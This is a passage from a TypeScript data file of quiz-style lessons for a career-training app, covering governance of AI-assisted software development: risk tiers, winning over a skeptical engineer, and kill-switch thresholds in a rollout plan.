              "Define explicit Risk Tiers: Green (docs/tests/scaffolding), Yellow (standard services with CI + peer review), Red (PCI/auth/crypto requiring Staff+ sign-off & threat check)",
              "Let every engineer decide privately",
              "Only allow AI on intern projects",
            ],
            correctIndex: 1,
            explanation:
              "Explicit risk tiers let teams capture immediate speed on low-risk work while giving Security deterministic human oversight on crown-jewel systems.",
            staffTakeaway:
              "Pair risk tiers with an enterprise ZDR gateway + pre-commit secret scanning + SBOM license checks.",
          },
        ],
      },
      {
        id: "j-sdlc-l7-3",
        journeyId: "journey-aisdlc-principal-governance",
        order: 3,
        title: "Executive Deadlock Scenario",
        subtitle: "Resolve a cross-org standoff without formal authority",
        type: "incident_case",
        xpReward: 85,
        estimatedMinutes: 7,
        storyIntro:
          "A respected Staff Engineer on Payments refuses to adopt the new AI-SDLC harness, calling it 'a shortcut that ruins craftsmanship.'",
        quizItems: [
          {
            id: "gov-inc1",
            category: "Influence Without Authority",
            question:
              "As Principal Engineer, how do you engage a skeptical Staff Engineer productively?",
            options: [
              "Escalate immediately to their VP to force compliance",
              "Listen deeply to their legitimate quality concerns, invite them to co-design the Red-zone ArchUnit/TDD guardrails and eval criteria, and let lighthouse team data speak",
              "Mock their skepticism in Slack",
              "Exclude Payments from all platform standards forever",
            ],
            correctIndex: 1,
            explanation:
              "Skeptical Staff engineers often spot real failure modes first. Turning their high bar into the team's deterministic CI guardrails converts a blocker into your strongest champion.",
            staffTakeaway:
              "In Staff+ behavioral interviews, co-opting skeptics through shared quality standards is a hallmark L7 signal.",
          },
        ],
      },
      {
        id: "j-sdlc-l7-4",
        journeyId: "journey-aisdlc-principal-governance",
        order: 4,
        title: "Boss Defense: 90-Day Regulated AI Rollout",
        subtitle: "Present your Principal Strategy RFC to CTO & CISO in Mock Studio",
        type: "boss_mock",
        xpReward: 120,
        estimatedMinutes: 25,
        storyIntro:
          "Step into the executive room and defend your 90-day SOC2/PCI AI-SDLC rollout.",
        linkedQuestionId: "aisdlc-adv-rfc-org-rollout",
        bossTitle: "CTO & CISO Executive Panel",
        bossRole: "Principal Strategy Defense",
        bossTaunt:
          "We need 2x delivery velocity AND zero PCI audit findings. Walk us through your exact 90-day plan and kill-switch metrics.",
        quizItems: [
          {
            id: "gov-boss1",
            category: "Boss Defense",
            question:
              "Why should every Principal rollout RFC include an explicit kill-switch / pause threshold?",
            options: [
              "It shows you expect the project to fail",
              "It builds immediate executive & Security trust by pre-committing to objective safety triggers (e.g., pause expansion if CFR rises >10% or any secret leak occurs)",
              "It is required by TypeScript",
              "It avoids writing unit tests",
            ],
            correctIndex: 1,
            explanation:
              "Pre-defining measurable guardrails and pause criteria turns emotional debates into objective, reversible engineering experiments.",
            staffTakeaway:
              "One-way vs. two-way door framing + explicit rollback triggers is pure Principal gold.",
          },
        ],
      },
    ],
  },
];

export const JOURNEY_MAP: Record<string, Journey> = JOURNEYS.reduce(
  (acc, j) => {
    acc[j.id] = j;
    return acc;
  },
  {} as Record<string, Journey>
);
